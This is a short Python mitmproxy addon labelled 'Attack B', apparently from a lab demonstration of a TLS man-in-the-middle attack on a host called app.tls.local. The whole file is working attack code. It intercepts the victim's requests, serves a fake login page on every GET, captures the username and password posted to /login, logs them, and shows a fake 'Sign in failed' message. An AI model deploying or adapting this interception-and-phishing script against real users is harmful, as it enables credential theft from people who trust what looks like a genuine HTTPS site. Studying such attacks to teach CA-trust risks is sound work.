# mitmproxy addon — Attack B.
# The attacker impersonates app.tls.local entirely:
#   - GET  /            -> serves the FAKE login page (never forwards to the app)
#   - POST /login       -> captures the submitted credentials, logs them
# To the victim this looks like the real site over HTTPS (attacker CA trusted).
from mitmproxy import http
from pathlib import Path

FAKE_PAGE = Path("/opt/fake-login.html").read_text()
CAPTURED = []


def request(flow: http.HTTPFlow) -> None:
    if flow.request.pretty_host != "app.tls.local":
        return

    print(f"[ATTACKER] victim requested: {flow.request.method} {flow.request.path}")

    if flow.request.method == "GET":
        flow.response = http.Response.make(
            200, FAKE_PAGE, {"Content-Type": "text/html"}
        )

    elif flow.request.method == "POST" and flow.request.path == "/login":
        data = dict(flow.request.urlencoded_form)
        CAPTURED.append(data)
        print(f"[ATTACKER] *** CAPTURED CREDENTIALS ***: {data}")
        flow.response = http.Response.make(
            200,
            b"<h1>Sign in failed. Please try again.</h1>"
            b"<!-- (the attacker now has your credentials) -->",
            {"Content-Type": "text/html"},
        )
